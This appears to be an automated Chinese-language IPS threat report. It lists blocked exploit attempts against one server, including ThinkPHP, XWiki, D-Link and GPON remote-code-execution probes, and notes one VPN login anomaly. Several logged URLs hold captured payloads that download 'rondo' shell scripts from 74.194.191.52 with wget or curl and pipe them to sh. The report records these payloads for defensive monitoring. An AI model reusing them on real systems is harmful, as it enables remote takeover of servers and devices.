# 🛡️ 綜合威脅分析報告 v3.5 + 威脅情報

**生成時間**: 2025-11-21 09:27:26
**分析範圍**: 過去 24 小時
**威脅情報源**: Blocklist.de, IPVoid
**情報查詢**: 50 次查詢, 0 次快取命中

---

## 📊 執行摘要


### 🚨 A. IPS 檢測到的真實攻擊 (38 種攻擊類型)

**🔥 威脅情報匹配**: 13 個已知惡意 IP 被識別


#### 🔴 PHPUnit.Eval-stdin.PHP.Remote.Code.Execution
- **嚴重性**: CRITICAL
- **攻擊次數**: 51
- **首次發現**: 2025-11-20T02:05:27.000Z
- **最後發現**: 2025-11-21T00:10:53.000Z
- **攻擊來源**: 192.159.99.95, 79.124.40.174
- **攻擊目標**: 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10)

**攻擊細節樣本**:
1. 192.159.99.95 → 192.0.2.10:80 (URL: `/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php`) | Action: dropped
2. 192.159.99.95 → 192.0.2.10:80 (URL: `/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php`) | Action: dropped


#### 🔴 ThinkPHP.Controller.Parameter.Remote.Code.Execution
- **嚴重性**: CRITICAL
- **攻擊次數**: 47
- **首次發現**: 2025-11-20T02:05:29.000Z
- **最後發現**: 2025-11-21T00:10:54.000Z
- **攻擊來源**: 192.159.99.95, 188.166.238.42
- **攻擊目標**: 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10)

**攻擊細節樣本**:
1. 192.159.99.95 → 192.0.2.10:80 (URL: `/public/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=%28wget%20-qO-%20http%3A%2F%2F74.194.191.52%2Frondo.txg.sh%7C%7Cbusybox%20wget%20-qO-%20http%3A%2F%2F74.194.191.52%2Frondo.txg.sh%7C%7Ccurl%20-s%20http%3A%2F%2F74.194.191.52%2Frondo.txg.sh%29%7Csh`) | Action: dropped
2. 192.159.99.95 → 192.0.2.10:80 (URL: `/index.php?s=captcha`) | Action: dropped


#### 🔴 D-Link.Devices.HNAP.SOAPAction-Header.Command.Execution
- **嚴重性**: CRITICAL
- **攻擊次數**: 17
- **首次發現**: 2025-11-20T02:05:34.000Z
- **最後發現**: 2025-11-21T00:10:59.000Z
- **攻擊來源**: 192.159.99.95, 202.168.84.152, 117.221.49.118
- **攻擊目標**: 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10)

**攻擊細節樣本**:
1. 192.159.99.95 → 192.0.2.10:80 (URL: `/HNAP1/`) | Action: dropped
2. 192.159.99.95 → 192.0.2.10:80 (URL: `/HNAP1/`) | Action: dropped


#### 🔴 Edimax.BR-6428NS.MP.Command.Injection
- **嚴重性**: CRITICAL
- **攻擊次數**: 16
- **首次發現**: 2025-11-20T02:05:33.000Z
- **最後發現**: 2025-11-21T00:10:58.000Z
- **攻擊來源**: 192.159.99.95
- **攻擊目標**: 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10)

**攻擊細節樣本**:
1. 192.159.99.95 → 192.0.2.10:80 (URL: `/goform/mp`) | Action: dropped
2. 192.159.99.95 → 192.0.2.10:80 (URL: `/goform/mp`) | Action: dropped


#### 🔴 XWiki.SolrSearch.Code.Injection
- **嚴重性**: CRITICAL
- **攻擊次數**: 15
- **首次發現**: 2025-11-20T02:05:35.000Z
- **最後發現**: 2025-11-21T00:10:59.000Z
- **攻擊來源**: 192.159.99.95
- **攻擊目標**: 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10)

**攻擊細節樣本**:
1. 192.159.99.95 → 192.0.2.10:80 (URL: `/xwiki/bin/get/Main/SolrSearch?media=rss&text=%7D%7D%7D%7B%7Basync%20async%3Dfalse%7D%7D%7B%7Bgroovy%7D%7D%5B%27sh%27%2C%20%27-c%27%2C%20%27%28wget%20-qO-%20http%3A%2F%2F74.194.191.52%2Frondo.sdu.sh%7C%7Cbusybox%20wget%20-qO-%20http%3A%2F%2F74.194.191.52%2Frondo.sdu.sh%7C%7Ccurl%20-s%20http%3A%2F%2F74.194.191.52%2Frondo.sdu.sh%29%7Csh%27%5D.execute%28%29.text%7B%7B%2Fgroovy%7D%7D%7B%7B%2Fasync%7D%7D`) | Action: dropped
2. 192.159.99.95 → 192.0.2.10:80 (URL: `/xwiki/bin/get/Main/SolrSearch?media=rss&text=%7D%7D%7D%7B%7Basync%20async%3Dfalse%7D%7D%7B%7Bgroovy%7D%7D%5B%27sh%27%2C%20%27-c%27%2C%20%27%28wget%20-qO-%20http%3A%2F%2F74.194.191.52%2Frondo.sdu.sh%7C%7Cbusybox%20wget%20-qO-%20http%3A%2F%2F74.194.191.52%2Frondo.sdu.sh%7C%7Ccurl%20-s%20http%3A%2F%2F74.194.191.52%2Frondo.sdu.sh%29%7Csh%27%5D.execute%28%29.text%7B%7B%2Fgroovy%7D%7D%7B%7B%2Fasync%7D%7D`) | Action: dropped


#### 🔴 Drupal.Core.Form.Rendering.Component.Remote.Code.Execution
- **嚴重性**: CRITICAL
- **攻擊次數**: 15
- **首次發現**: 2025-11-20T02:05:35.000Z
- **最後發現**: 2025-11-21T00:10:59.000Z
- **攻擊來源**: 192.159.99.95
- **攻擊目標**: 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10)

**攻擊細節樣本**:
1. 192.159.99.95 → 192.0.2.10:80 (URL: `/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax`) | Action: dropped
2. 192.159.99.95 → 192.0.2.10:80 (URL: `/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax`) | Action: dropped


#### 🔴 NETGEAR.macAddress.Remote.Command.Execution
- **嚴重性**: CRITICAL
- **攻擊次數**: 15
- **首次發現**: 2025-11-20T02:05:30.000Z
- **最後發現**: 2025-11-21T00:10:55.000Z
- **攻擊來源**: 192.159.99.95
- **攻擊目標**: 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10)

**攻擊細節樣本**:
1. 192.159.99.95 → 192.0.2.10:80 (URL: `/boardDataWW.php`) | Action: dropped
2. 192.159.99.95 → 192.0.2.10:80 (URL: `/boardDataWW.php`) | Action: dropped


#### 🔴 D-Link.Devices.account_mgr.cgi.Command.Injection
- **嚴重性**: CRITICAL
- **攻擊次數**: 15
- **首次發現**: 2025-11-20T02:05:33.000Z
- **最後發現**: 2025-11-20T22:15:46.000Z
- **攻擊來源**: 192.159.99.95
- **攻擊目標**: 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10)

**攻擊細節樣本**:
1. 192.159.99.95 → 192.0.2.10:80 (URL: `/cgi-bin/account_mgr.cgi?cmd=cgi_user_add&name=%27%3Bwget%20-qO-%20http%3A%2F%2F74.194.191.52%2Frondo.djc.sh%7Csh%3B%27`) | Action: dropped
2. 192.159.99.95 → 192.0.2.10:80 (URL: `/cgi-bin/account_mgr.cgi?cmd=cgi_user_add&name=%27%3Bwget%20-qO-%20http%3A%2F%2F74.194.191.52%2Frondo.djc.sh%7Csh%3B%27`) | Action: dropped


#### 🔴 DZS.GPON.Remote.Code.Execution
- **嚴重性**: CRITICAL
- **攻擊次數**: 14
- **首次發現**: 2025-11-20T02:05:31.000Z
- **最後發現**: 2025-11-21T00:40:15.000Z
- **攻擊來源**: 192.159.99.95, 61.3.18.156, 117.205.170.226
- **攻擊目標**: 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10)

**攻擊細節樣本**:
1. 117.205.170.226 → 192.0.2.10:80 (URL: `/GponForm/diag_Form?images/`) | Action: dropped
2. 192.159.99.95 → 192.0.2.10:80 (URL: `/GponForm/diag_Form?images/`) | Action: dropped


#### 🔴 Ralink.SDK.goform.SystemCommand.Command.Injection
- **嚴重性**: CRITICAL
- **攻擊次數**: 14
- **首次發現**: 2025-11-20T02:05:32.000Z
- **最後發現**: 2025-11-21T00:10:56.000Z
- **攻擊來源**: 192.159.99.95
- **攻擊目標**: 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10), 192.0.2.10 (192.0.2.10)

**攻擊細節樣本**:
1. 192.159.99.95 → 192.0.2.10:80 (URL: `/goform/SystemCommand`) | Action: dropped
2. 192.159.99.95 → 192.0.2.10:80 (URL: `/goform/SystemCommand`) | Action: dropped


### ✅ B. 掃描行為
無檢測到掃描


### 🔐 C. VPN 登入異常 (1 個異常用戶)


#### ⚠️ 用戶: aaa
- **異常**: 同一用戶從 3 個不同 IP 登入
- **登入次數**: 0
- **來源 IP**: 101.178.242.25, 114.172.140.20, 194.2.243.96
- **嚴重性**: MEDIUM


### ✅ D. 防火牆封鎖事件
無封鎖事件


---

## 💡 安全建議

1. **立即處理高危攻擊**: IPS 已檢測到真實攻擊，建議立即檢查受影響資產
3. **VPN 帳號檢查**: 發現異常登入模式，建議啟用 MFA

---

*報告由 Advanced Threat Analyzer v3.0 自動生成*
*整合數據源: FortiGate IPS + Traffic + VPN + 資產標記*
